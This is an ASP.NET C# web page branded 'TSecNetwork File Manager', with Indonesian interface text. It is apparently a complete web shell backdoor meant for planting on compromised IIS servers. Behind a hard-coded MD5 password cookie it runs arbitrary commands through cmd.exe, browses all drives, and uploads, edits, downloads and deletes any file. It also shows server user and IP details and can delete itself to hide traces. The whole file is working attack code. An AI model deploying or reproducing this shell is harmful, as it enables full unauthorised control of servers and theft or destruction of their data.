<%@ Page Language="C#" ValidateRequest="false" %>
<%@ Import Namespace="System" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.Data" %>
<%@ Import Namespace="System.Web" %>
<%@ Import Namespace="System.Text" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.Runtime.InteropServices" %>

<script runat="server">
    [DllImport("kernel32.dll", EntryPoint = "GetDriveTypeA")]
    public static extern int GetDriveType(string nDrive);

    private const string AUTH_MD5 = "203385290fe310ae2f2e57f10d560832";

    private string currentDir;
    private string message = "";

    private string Md5Hex(string input)
    {
        if (input == null) input = "";
        string hash = System.Web.Security.FormsAuthentication.HashPasswordForStoringInConfigFile(input, "MD5");
        return hash == null ? "" : hash.ToLower();
    }

    private bool IsAuthenticated()
    {
        HttpCookie c = Request.Cookies["tsec_auth"];
        if (c != null && !string.IsNullOrEmpty(c.Value))
        {
            if (c.Value.ToLower() == AUTH_MD5) return true;
        }
        return false;
    }

    private string ReadRawBody()
    {
        try
        {
            Request.InputStream.Position = 0;
            using (StreamReader sr = new StreamReader(Request.InputStream, Encoding.UTF8))
            {
                return sr.ReadToEnd();
            }
        }
        catch { return ""; }
    }

    private string ParseFormValue(string raw, string key)
    {
        if (string.IsNullOrEmpty(raw)) return "";
        string[] pairs = raw.Split('&');
        for (int i = 0; i < pairs.Length; i++)
        {
            int idx = pairs[i].IndexOf('=');
            if (idx > 0)
            {
                string k = HttpUtility.UrlDecode(pairs[i].Substring(0, idx));
                if (k == key)
                    return HttpUtility.UrlDecode(pairs[i].Substring(idx + 1));
            }
        }
        return "";
    }

    protected void Page_Load(object sender, EventArgs e)
    {
        Response.ContentType = "text/html; charset=utf-8";
        Response.Cache.SetCacheability(HttpCacheability.NoCache);

        string scriptName = Request.ServerVariables["SCRIPT_NAME"];
        string action = Request.QueryString["a"];

        // Logout
        if (action == "logout")
        {
            HttpCookie c = new HttpCookie("tsec_auth", "");
            c.Expires = DateTime.Now.AddDays(-1);
            Response.Cookies.Add(c);
            Response.Redirect(scriptName);
            return;
        }

        // Cek login
        if (!IsAuthenticated())
        {
            if (Request.HttpMethod == "POST")
            {
                string cType = (Request.ContentType == null ? "" : Request.ContentType.ToLower());
                string postAction = "";
                string pass = "";

                if (cType.IndexOf("application/x-www-form-urlencoded") >= 0)
                {
                    string rawLogin = ReadRawBody();
                    postAction = ParseFormValue(rawLogin, "a");
                    pass = ParseFormValue(rawLogin, "pass");
                }
                else
                {
                    postAction = Request.Form["a"];
                    pass = Request.Form["pass"];
                }

                if (postAction == "login")
                {
                    if (Md5Hex(pass) == AUTH_MD5)
                    {
                        HttpCookie c = new HttpCookie("tsec_auth", AUTH_MD5);
                        c.Expires = DateTime.Now.AddDays(7);
                        Response.Cookies.Add(c);

                        string d = Request.QueryString["d"];
                        string target = scriptName + (string.IsNullOrEmpty(d) ? "" : "?d=" + HttpUtility.UrlEncode(d));
                        Response.Redirect(target);
                        return;
                    }
                    else
                    {
                        RenderLogin("Password salah. Akses ditolak.");
                        return;
                    }
                }
            }
            RenderLogin("");
            return;
        }

        try
        {
            string q = Request.QueryString["d"];
            currentDir = string.IsNullOrEmpty(q) ? Server.MapPath("./") : q;

            string file = Request.QueryString["f"];

            // POST handling (save, exec, upload, removeself)
            if (Request.HttpMethod == "POST")
            {
                string contentType = (Request.ContentType == null ? "" : Request.ContentType.ToLower());

                if (contentType.IndexOf("application/x-www-form-urlencoded") >= 0)
                {
                    string raw = ReadRawBody();
                    string postAction = ParseFormValue(raw, "a");

                    if (postAction == "save")
                    {
                        string fPath = ParseFormValue(raw, "f");
                        string content = ParseFormValue(raw, "content");
                        File.WriteAllText(fPath, content, new UTF8Encoding(false));
                        message = "File Saved Successfully";
                    }
                    else if (postAction == "exec")
                    {
                        string cmd = ParseFormValue(raw, "cmd");
                        message = ExecCmd(cmd);
                    }
                    else if (postAction == "removeself")
                    {
                        try
                        {
                            new FileInfo(Server.MapPath(Request.Path)).Delete();
                            message = "Self removed";
                        }
                        catch (Exception ex) { message = ex.Message; }
                    }
                }
                else
                {
                    string postAction = Request.Form["a"];
                    if (postAction == "upload")
                    {
                        if (Request.Files.Count > 0 && Request.Files[0].ContentLength > 0)
                        {
                            string fname = Path.GetFileName(Request.Files[0].FileName);
                            string full = Path.Combine(currentDir, fname);
                            Request.Files[0].SaveAs(full);
                            message = "File : " + fname + " Uploaded Successfully";
                        }
                        else
                        {
                            message = "No File specified";
                        }
                    }
                    else if (postAction == "removeself")
                    {
                        try
                        {
                            new FileInfo(Server.MapPath(Request.Path)).Delete();
                            message = "Self removed";
                        }
                        catch (Exception ex) { message = ex.Message; }
                    }
                }

                RenderShell(null, "list");
                return;
            }

            // GET actions (download / delete / edit)
            if (!string.IsNullOrEmpty(action) && !string.IsNullOrEmpty(file))
            {
                switch (action)
                {
                    case "download": DoDownload(file); return;
                    case "delete":   DoDelete(file);   break;
                    case "edit":     RenderShell(file, "edit"); return;
                }
            }

            RenderShell(null, "list");
        }
        catch (System.Threading.ThreadAbortException)
        {
            // abaikan dari Response.End()
        }
        catch (Exception ex)
        {
            Response.Write("<pre style='color:#a00;font-family:Tahoma'>" + HttpUtility.HtmlEncode(ex.Message) + "</pre>");
        }
    }

    private void DoDownload(string path)
    {
        if (!File.Exists(path)) { Response.Write("File not found"); return; }
        byte[] buf = File.ReadAllBytes(path);
        Response.ClearHeaders();
        Response.ClearContent();
        Response.ContentType = "application/octet-stream";
        Response.AddHeader("Content-Disposition", "attachment; filename=" + Path.GetFileName(path));
        Response.BinaryWrite(buf);
        Response.End();
    }

    private void DoDelete(string path)
    {
        try
        {
            new FileInfo(path).Delete();
            message = "File : " + Path.GetFileName(path) + " Deleted Successfully";
        }
        catch (Exception ex) { message = ex.Message; }
    }

    private string ExecCmd(string cmd)
    {
        ProcessStartInfo psi = new ProcessStartInfo("cmd", "/c " + cmd);
        psi.RedirectStandardOutput = true;
        psi.UseShellExecute = false;
        psi.CreateNoWindow = true;

        Process p = Process.Start(psi);
        string res = p.StandardOutput.ReadToEnd();
        p.WaitForExit();
        return HttpUtility.HtmlEncode(res);
    }

    private string GetDriveList()
    {
        StringBuilder sb = new StringBuilder();
        string curDrive = "";
        try { curDrive = Path.GetPathRoot(currentDir); } catch { }

        string[] drives = Directory.GetLogicalDrives();
        for (int i = 0; i < drives.Length; i++)
        {
            string d = drives[i];
            if (GetDriveType(d) == 3)
            {
                string sel = (curDrive != null && string.Equals(d, curDrive, StringComparison.OrdinalIgnoreCase)) ? " selected" : "";
                sb.Append("<option value='" + d + "'" + sel + ">" + d + "</option>");
            }
        }
        return sb.ToString();
    }

    private void RenderLogin(string err)
    {
        StringBuilder sb = new StringBuilder();
        sb.Append("<!DOCTYPE html><html><head><meta charset='utf-8'>");
        sb.Append("<title>TSecNetwork File Manager - Login</title>");
        sb.Append("<style>");
        sb.Append("*{box-sizing:border-box;}");
        sb.Append("body{margin:0;height:100vh;background:linear-gradient(180deg,#dbe6f2 0%,#c2d3e6 100%);font-family:Tahoma,Arial,sans-serif;font-size:12px;display:flex;align-items:center;justify-content:center;}");
        sb.Append(".win{width:390px;background:#f5f8fc;border:1px solid #93a9c0;border-radius:7px;box-shadow:0 10px 24px rgba(40,60,90,0.22);overflow:hidden;}");
        sb.Append(".tbar{background:linear-gradient(180deg,#739fd3 0%,#4575ac 100%);color:#fff;font-weight:bold;font-size:13px;padding:8px 12px;display:flex;justify-content:space-between;align-items:center;}");
        sb.Append(".xbtn{background:#c94b35;border:1px solid #fff;border-radius:3px;width:20px;height:20px;text-align:center;line-height:17px;font-size:11px;}");
        sb.Append(".banner{background:#fff;border-bottom:1px solid #d0dbe8;padding:14px 16px;display:flex;align-items:center;gap:12px;}");
        sb.Append(".logo{width:40px;height:40px;background:linear-gradient(135deg,#5284bc,#2c5d95);border:1px solid #234b78;border-radius:6px;color:#fff;font-weight:bold;font-size:16px;display:flex;align-items:center;justify-content:center;}");
        sb.Append(".banner h1{margin:0;font-size:15px;color:#244a73;}");
        sb.Append(".banner p{margin:3px 0 0;font-size:11px;color:#62748a;}");
        sb.Append(".body{padding:16px;}");
        sb.Append("label{display:block;font-weight:bold;font-size:11px;color:#2c425c;margin-bottom:5px;}");
        sb.Append(".inp{width:100%;padding:7px 9px;border:1px solid #97abc0;border-radius:3px;background:#fff;color:#1c2b3a;font-family:Tahoma;font-size:12px;outline:none;}");
        sb.Append(".inp:focus{border-color:#4575ac;}");
        sb.Append(".err{background:#fdecea;border:1px solid #e2a59e;color:#9b2c22;padding:7px 9px;border-radius:3px;margin-bottom:12px;font-size:11px;}");
        sb.Append(".hint{margin-top:10px;color:#6e7e92;font-size:11px;}");
        sb.Append(".foot{background:#e9eff7;border-top:1px solid #d0dbe8;padding:10px 16px;display:flex;justify-content:space-between;align-items:center;}");
        sb.Append(".btn{background:linear-gradient(180deg,#ffffff 0%,#dfe7f0 100%);border:1px solid #728ca8;border-radius:3px;padding:5px 16px;font-family:Tahoma;font-size:11px;color:#1b2d42;cursor:pointer;font-weight:bold;}");
        sb.Append(".btn:hover{border-color:#2c5d95;background:linear-gradient(180deg,#ffffff 0%,#d2dfed 100%);}");
        sb.Append("</style></head><body>");
        sb.Append("<div class='win'>");
        sb.Append("<div class='tbar'><span>TSecNetwork File Manager</span><div class='xbtn'>X</div></div>");
        sb.Append("<div class='banner'><div class='logo'>TS</div><div><h1>TSecNetwork File Manager</h1><p>Masukkan password untuk membuka panel.</p></div></div>");
        sb.Append("<form method='post' action='' autocomplete='off'>");
        sb.Append("<input type='hidden' name='a' value='login'>");
        sb.Append("<div class='body'>");

        if (!string.IsNullOrEmpty(err))
            sb.Append("<div class='err'>" + HttpUtility.HtmlEncode(err) + "</div>");

        sb.Append("<label for='pass'>PASSWORD</label>");
        sb.Append("<input type='password' id='pass' name='pass' class='inp' placeholder='Masukkan password...' autofocus required>");
        sb.Append("<div class='hint'>Autentikasi MD5 terenkripsi.</div>");
        sb.Append("</div>");
        sb.Append("<div class='foot'><span style='color:#6e7e92;font-size:11px;'>TSecNetwork &copy; 2024</span><button type='submit' class='btn'>Log In</button></div>");
        sb.Append("</form></div></body></html>");

        Response.Write(sb.ToString());
    }

    private void RenderShell(string editFile, string mode)
    {
        string scriptName = Request.ServerVariables["SCRIPT_NAME"];
        string encDir = HttpUtility.UrlEncode(currentDir);
        StringBuilder sb = new StringBuilder();

        sb.Append("<!DOCTYPE html><html><head><meta charset='utf-8'>");
        sb.Append("<title>TSecNetwork File Manager</title>");
        sb.Append("<style>");
        sb.Append("*{box-sizing:border-box;}");
        sb.Append("body{margin:0;padding:14px;background:linear-gradient(180deg,#dbe6f2 0%,#c2d3e6 100%);font-family:Tahoma,Arial,sans-serif;font-size:12px;color:#1d2b3a;}");
        sb.Append(".win{max-width:1180px;margin:0 auto;background:#f5f8fc;border:1px solid #93a9c0;border-radius:7px;box-shadow:0 10px 24px rgba(40,60,90,0.2);overflow:hidden;}");
        sb.Append(".tbar{background:linear-gradient(180deg,#739fd3 0%,#4575ac 100%);color:#fff;font-weight:bold;font-size:13px;padding:7px 12px;display:flex;justify-content:space-between;align-items:center;}");
        sb.Append(".logout{color:#fff;text-decoration:none;font-size:11px;background:rgba(0,0,0,0.2);border:1px solid rgba(255,255,255,0.6);padding:2px 8px;border-radius:3px;}");
        sb.Append(".logout:hover{background:rgba(255,255,255,0.2);}");
        sb.Append(".infobar{background:#e9eff7;border-bottom:1px solid #cbd8e7;padding:6px 12px;display:flex;flex-wrap:wrap;gap:18px;font-size:11px;color:#273b52;}");
        sb.Append(".infobar b{color:#2a568c;}");
        sb.Append(".menubar{background:#f0f5fa;border-bottom:1px solid #cbd8e7;padding:5px 12px;display:flex;flex-wrap:wrap;gap:8px;align-items:center;}");
        sb.Append(".menubar a,.menubar button{font-family:Tahoma;font-size:11px;color:#1d3b5c;text-decoration:none;background:#f9fbfd;border:1px solid #b5c5d8;border-radius:3px;padding:3px 9px;cursor:pointer;}");
        sb.Append(".menubar a:hover,.menubar button:hover{background:#dce9f8;border-color:#6e94bd;}");
        sb.Append(".menubar .danger{color:#9e2a2a;border-color:#d7aba6;background:#fdf2f1;}");
        sb.Append(".menubar .danger:hover{background:#f9dfdc;}");
        sb.Append(".toolbar{background:#f2f6fb;border-bottom:1px solid #cbd8e7;padding:7px 12px;display:flex;flex-wrap:wrap;gap:14px;align-items:center;}");
        sb.Append(".toolgroup{display:flex;align-items:center;gap:6px;}");
        sb.Append(".toolgroup span{font-weight:bold;color:#2a568c;font-size:11px;}");
        sb.Append(".inp,.sel{padding:4px 7px;border:1px solid #97abc0;border-radius:3px;background:#fff;color:#1c2b3a;font-family:Tahoma;font-size:12px;outline:none;}");
        sb.Append(".inp:focus,.sel:focus{border-color:#4575ac;}");
        sb.Append(".btn{background:linear-gradient(180deg,#ffffff 0%,#dfe7f0 100%);border:1px solid #728ca8;border-radius:3px;padding:4px 12px;font-family:Tahoma;font-size:11px;color:#1b2d42;cursor:pointer;font-weight:bold;}");
        sb.Append(".btn:hover{border-color:#2c5d95;background:linear-gradient(180deg,#ffffff 0%,#d2dfed 100%);}");
        sb.Append(".msg{background:#edf7e6;border-bottom:1px solid #b8d8a6;color:#265a1e;padding:7px 12px;font-weight:bold;font-size:11px;}");
        sb.Append(".content{background:#ffffff;padding:10px;}");
        sb.Append("table.grid{width:100%;border-collapse:collapse;background:#fff;border:1px solid #bccbdb;font-size:12px;}");
        sb.Append("table.grid th{background:linear-gradient(180deg,#f8fafc 0%,#dfe8f2 100%);border-right:1px solid #c2d0e0;border-bottom:1px solid #bccbdb;padding:6px 8px;text-align:left;color:#23466e;font-size:11px;}");
        sb.Append("table.grid td{padding:6px 8px;border-bottom:1px solid #e6edf4;vertical-align:middle;color:#1d2b3a;}");
        sb.Append("table.grid tr:nth-child(even) td{background:#f7fafd;}");
        sb.Append("table.grid tr:hover td{background:#e6f0fc;}");
        sb.Append("table.grid a{color:#1a58a0;text-decoration:none;font-weight:bold;}");
        sb.Append("table.grid a:hover{text-decoration:underline;}");
        sb.Append(".badge-dir{display:inline-block;background:#fff3cd;border:1px solid #d9b64a;color:#7a5a00;padding:1px 6px;border-radius:3px;font-size:10px;font-weight:bold;}");
        sb.Append(".badge-file{display:inline-block;background:#e1eefc;border:1px solid #8fb3d9;color:#1d4d82;padding:1px 6px;border-radius:3px;font-size:10px;font-weight:bold;}");
        sb.Append(".act{display:inline-block;padding:2px 7px;border-radius:3px;font-size:11px;text-decoration:none;font-weight:bold;border:1px solid #9ab2cc;background:#f2f7fc;color:#1c4e82;}");
        sb.Append(".act:hover{background:#d9e9fa;text-decoration:none;}");
        sb.Append(".act-del{border-color:#d19b95;background:#fdf0ef;color:#9b2c22;}");
        sb.Append(".act-del:hover{background:#f8dcd9;}");
        sb.Append(".panel{background:#f1f5fa;border:1px solid #c2d0e0;border-radius:5px;padding:12px;margin-bottom:10px;}");
        sb.Append(".panel h3{margin:0 0 8px 0;font-size:12px;color:#23466e;border-bottom:1px solid #cdd9e7;padding-bottom:5px;}");
        sb.Append(".txtarea{width:100%;height:280px;border:1px solid #97abc0;border-radius:3px;padding:9px;font-family:Consolas,Courier New,monospace;font-size:12px;background:#fff;color:#1c2b3a;}");
        sb.Append(".status{background:#e9eff7;border-top:1px solid #cbd8e7;padding:6px 12px;display:flex;justify-content:space-between;font-size:11px;color:#4a5d73;}");
        sb.Append("</style></head><body>");

        sb.Append("<div class='win'>");

        // Title bar
        sb.Append("<div class='tbar'>");
        sb.Append("<span>TSecNetwork File Manager &mdash; " + HttpUtility.HtmlEncode(currentDir) + "</span>");
        sb.Append("<a class='logout' href='" + scriptName + "?a=logout'>Log Out</a>");
        sb.Append("</div>");

        // Info bar
        sb.Append("<div class='infobar'>");
        sb.Append("<div><b>System:</b> " + Environment.OSVersion + "</div>");
        sb.Append("<div><b>User Log:</b> " + Environment.UserName + "</div>");
        sb.Append("<div><b>Server IP:</b> " + Request.ServerVariables["LOCAL_ADDR"] + "</div>");
        sb.Append("<div><b>Your IP:</b> " + Request.ServerVariables["REMOTE_ADDR"] + "</div>");
        sb.Append("</div>");

        // Menu bar
        sb.Append("<div class='menubar'>");
        sb.Append("<a href='" + scriptName + "'>Home</a>");
        sb.Append("<a href='" + scriptName + "?d=" + encDir + "'>Refresh</a>");
        sb.Append("<a href='" + scriptName + "?d=" + encDir + "&m=exec'>Execute Command</a>");
        sb.Append("<a href='" + scriptName + "?d=" + encDir + "&m=upload'>Upload File</a>");
        sb.Append("<form method='post' action='" + scriptName + "?d=" + encDir + "' style='display:inline;margin:0'>");
        sb.Append("<input type='hidden' name='a' value='removeself'>");
        sb.Append("<button type='submit' class='danger'>Remove Self</button>");
        sb.Append("</form>");
        sb.Append("</div>");

        // Toolbar
        sb.Append("<div class='toolbar'>");
        sb.Append("<form method='get' action='" + scriptName + "' class='toolgroup'>");
        sb.Append("<span>PATH INFO:</span>");
        sb.Append("<input type='text' name='d' value='" + HttpUtility.HtmlAttributeEncode(currentDir) + "' class='inp' style='width:360px;' />");
        sb.Append("<button type='submit' class='btn'>View</button>");
        sb.Append("</form>");

        sb.Append("<form method='get' action='" + scriptName + "' class='toolgroup'>");
        sb.Append("<span>DRIVERS:</span>");
        sb.Append("<select name='d' class='sel'>" + GetDriveList() + "</select>");
        sb.Append("<button type='submit' class='btn'>Go</button>");
        sb.Append("</form>");
        sb.Append("</div>");

        // Message
        if (!string.IsNullOrEmpty(message))
        {
            sb.Append("<div class='msg'>" + message + "</div>");
        }

        string uiMode = Request.QueryString["m"];

        // Exec & Upload panels
        if (uiMode == "exec")
        {
            sb.Append("<div class='content'>");
            sb.Append("<div class='panel'>");
            sb.Append("<h3>Execute Command (cmd.exe /c)</h3>");
            sb.Append("<form method='post' action='" + scriptName + "?d=" + encDir + "'>");
            sb.Append("<input type='hidden' name='a' value='exec'>");
            sb.Append("<span style='font-weight:bold;color:#23466e;'>Command :</span> ");
            sb.Append("<input type='text' name='cmd' class='inp' style='width:65%;' placeholder='contoh: whoami' required> ");
            sb.Append("<button type='submit' class='btn'>Execute</button>");
            sb.Append("</form>");
            sb.Append("</div>");
            sb.Append("</div>");
        }
        else if (uiMode == "upload")
        {
            sb.Append("<div class='content'>");
            sb.Append("<div class='panel'>");
            sb.Append("<h3>Upload File ke Folder: " + HttpUtility.HtmlEncode(currentDir) + "</h3>");
            sb.Append("<form method='post' action='" + scriptName + "?d=" + encDir + "' enctype='multipart/form-data'>");
            sb.Append("<input type='hidden' name='a' value='upload'>");
            sb.Append("<span style='font-weight:bold;color:#23466e;'>File Upload :</span> ");
            sb.Append("<input type='file' name='file1' style='font-family:Tahoma;font-size:12px;'> ");
            sb.Append("<button type='submit' class='btn'>Upload</button>");
            sb.Append("</form>");
            sb.Append("</div>");
            sb.Append("</div>");
        }

        // Edit mode
        if (mode == "edit" && editFile != null)
        {
            string content = File.Exists(editFile) ? File.ReadAllText(editFile) : "";
            sb.Append("<div class='content'>");
            sb.Append("<div class='panel'>");
            sb.Append("<h3>Edit File: " + HttpUtility.HtmlEncode(editFile) + "</h3>");
            sb.Append("<form method='post' action='" + scriptName + "?d=" + encDir + "'>");
            sb.Append("<input type='hidden' name='a' value='save'>");
            sb.Append("<input type='hidden' name='f' value='" + HttpUtility.HtmlAttributeEncode(editFile) + "'>");
            sb.Append("<textarea name='content' class='txtarea'>" + HttpUtility.HtmlEncode(content) + "</textarea>");
            sb.Append("<div style='margin-top:8px;display:flex;gap:8px;'>");
            sb.Append("<button type='submit' class='btn'>Save</button>");
            sb.Append("<a href='" + scriptName + "?d=" + encDir + "' class='btn' style='text-decoration:none;display:inline-block;'>Cancel</a>");
            sb.Append("</div>");
            sb.Append("</form>");
            sb.Append("</div>");
            sb.Append("</div>");
            sb.Append("<div class='status'><span>Virtual: http://" + Request.ServerVariables["SERVER_NAME"] + scriptName + "</span><span>TSecNetwork File Manager</span></div>");
            sb.Append("</div></body></html>");
            Response.Write(sb.ToString());
            return;
        }

        // File table
        sb.Append("<div class='content'>");
        sb.Append("<table class='grid'>");
        sb.Append("<tr>");
        sb.Append("<th style='width:85px;'>Type</th>");
        sb.Append("<th>Name</th>");
        sb.Append("<th style='width:120px;'>Size</th>");
        sb.Append("<th style='width:90px;text-align:center;'>Edit</th>");
        sb.Append("<th style='width:110px;text-align:center;'>Download</th>");
        sb.Append("<th style='width:95px;text-align:center;'>Delete</th>");
        sb.Append("</tr>");

        try
        {
            DirectoryInfo di = new DirectoryInfo(currentDir);
            string baseUrl = scriptName + "?d=" + encDir;

            DirectoryInfo[] dirs = di.GetDirectories();
            for (int i = 0; i < dirs.Length; i++)
            {
                DirectoryInfo sub = dirs[i];
                string link = scriptName + "?d=" + HttpUtility.UrlEncode(sub.FullName);
                sb.Append("<tr>");
                sb.Append("<td><span class='badge-dir'>Folder</span></td>");
                sb.Append("<td><a href='" + link + "'>&#128193; " + HttpUtility.HtmlEncode(sub.Name) + "</a></td>");
                sb.Append("<td>-</td>");
                sb.Append("<td style='text-align:center;color:#8a99aa;'>-</td>");
                sb.Append("<td style='text-align:center;color:#8a99aa;'>-</td>");
                sb.Append("<td style='text-align:center;color:#8a99aa;'>-</td>");
                sb.Append("</tr>");
            }

            FileInfo[] files = di.GetFiles();
            for (int i = 0; i < files.Length; i++)
            {
                FileInfo f = files[i];
                string encFull = HttpUtility.UrlEncode(f.FullName);
                sb.Append("<tr>");
                sb.Append("<td><span class='badge-file'>File</span></td>");
                sb.Append("<td>&#128196; " + HttpUtility.HtmlEncode(f.Name) + "</td>");
                sb.Append("<td>" + f.Length.ToString("N0") + " bytes</td>");
                sb.Append("<td style='text-align:center;'><a class='act' href='" + baseUrl + "&a=edit&f=" + encFull + "'>Edit</a></td>");
                sb.Append("<td style='text-align:center;'><a class='act' href='" + baseUrl + "&a=download&f=" + encFull + "'>Download</a></td>");
                sb.Append("<td style='text-align:center;'><a class='act act-del' href='" + baseUrl + "&a=delete&f=" + encFull + "'>Delete</a></td>");
                sb.Append("</tr>");
            }
        }
        catch (Exception ex)
        {
            sb.Append("<tr><td colspan='6' style='color:#a00;padding:10px;font-weight:bold;'>Error: " + HttpUtility.HtmlEncode(ex.Message) + "</td></tr>");
        }

        sb.Append("</table>");
        sb.Append("</div>");

        sb.Append("<div class='status'>");
        sb.Append("<span>Virtual: http://" + Request.ServerVariables["SERVER_NAME"] + scriptName + "</span>");
        sb.Append("<span>TSecNetwork File Manager &mdash; CONTACT: thqxploit1337@protonmail.com</span>");
        sb.Append("</div>");

        sb.Append("</div></body></html>");
        Response.Write(sb.ToString());
    }
</script>
